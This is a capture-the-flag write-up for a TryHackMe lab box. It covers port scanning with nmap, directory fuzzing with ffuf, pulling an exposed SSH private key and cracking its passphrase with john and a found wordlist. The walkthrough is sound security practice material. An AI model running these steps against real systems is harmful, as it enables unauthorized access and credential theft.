

```
◄ 0s ◎ nmap -sC -sV -p- --min-rate 1000 10.48.167.52 -o nmap-scan.txt                                                                                         □ THM-lockin/GamingServer 16:41
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 16:46 +0530
Nmap scan report for 10.48.167.52
Host is up (0.27s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 34:0e:fe:06:12:67:3e:a4:eb:ab:7a:c4:81:6d:fe:a9 (RSA)
|   256 49:61:1e:f4:52:6e:7b:29:98:db:30:2d:16:ed:f4:8b (ECDSA)
|_  256 b8:60:c4:5b:b7:b2:d0:23:a0:c7:56:59:5c:63:1e:c4 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: House of danak
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 109.15 seconds
                                                                                                                                                                                             
◄ 1m49s ◎
```

In `robots.txt` I found an endpoint `/uploads/`

<img width="438" height="190" alt="image" src="https://github.com/user-attachments/assets/ac5b1fb5-5ade-4ec2-bace-3cc55eca9cb8" />

In that I found 3 files present in it.
- `dict.lst`: looks like a wordlist, might be useful for password fuzzing
- `manifesto.txt`: a note
- `meme.jpg`: might hide some details inside it

And then I parallely did fuzzing to find more endpoints where I found an endpoint `/secret`

```
◄ 0s ○ ffuf -u http://10.48.167.52/FUZZ -w /usr/share/wordlists/dirb/common.txt                                                                               □ THM-lockin/GamingServer 17:52

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.48.167.52/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

                        [Status: 200, Size: 2762, Words: 241, Lines: 78, Duration: 2653ms]
.htpasswd               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 2655ms]
.hta                    [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 3468ms]
.htaccess               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 4523ms]
index.html              [Status: 200, Size: 2762, Words: 241, Lines: 78, Duration: 435ms]
robots.txt              [Status: 200, Size: 33, Words: 3, Lines: 4, Duration: 98ms]
secret                  [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 78ms]
server-status           [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 127ms]
uploads                 [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 115ms]
:: Progress: [4614/4614] :: Job [1/1] :: 376 req/sec :: Duration: [0:00:18] :: Errors: 0 ::
                                                                                                                                                                                             
◄ 18s ◎
```

Went to `/secrets` and it had a `secretKey` file which has the private key. So now lets use the wordlist and check whether it can crack the passphrase.

First I converted the private key to its has using `ssh2john` and then used `john` to crack it using the wordlist file we retrieved in `/uplads/`

```
◄ 0s ◎ john id_rsa.hash --wordlist=dict.lst                                                                                                                   □ THM-lockin/GamingServer 18:06
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [MD5/bcrypt-pbkdf/[3]DES/AES 32/64])
Cost 1 (KDF/cipher [0:MD5/AES 1:MD5/[3]DES 2:bcrypt-pbkdf/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 12 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
letmein          (id_rsa)     
1g 0:00:00:00 DONE (2026-12-18 18:06) 100.0g/s 22200p/s 22200c/s 22200C/s 2003..starwars
Use the "--show" option to display all of the cracked passwords reliably
Session completed
                                                                                                                                                                                             
◄ 1s ◎
```

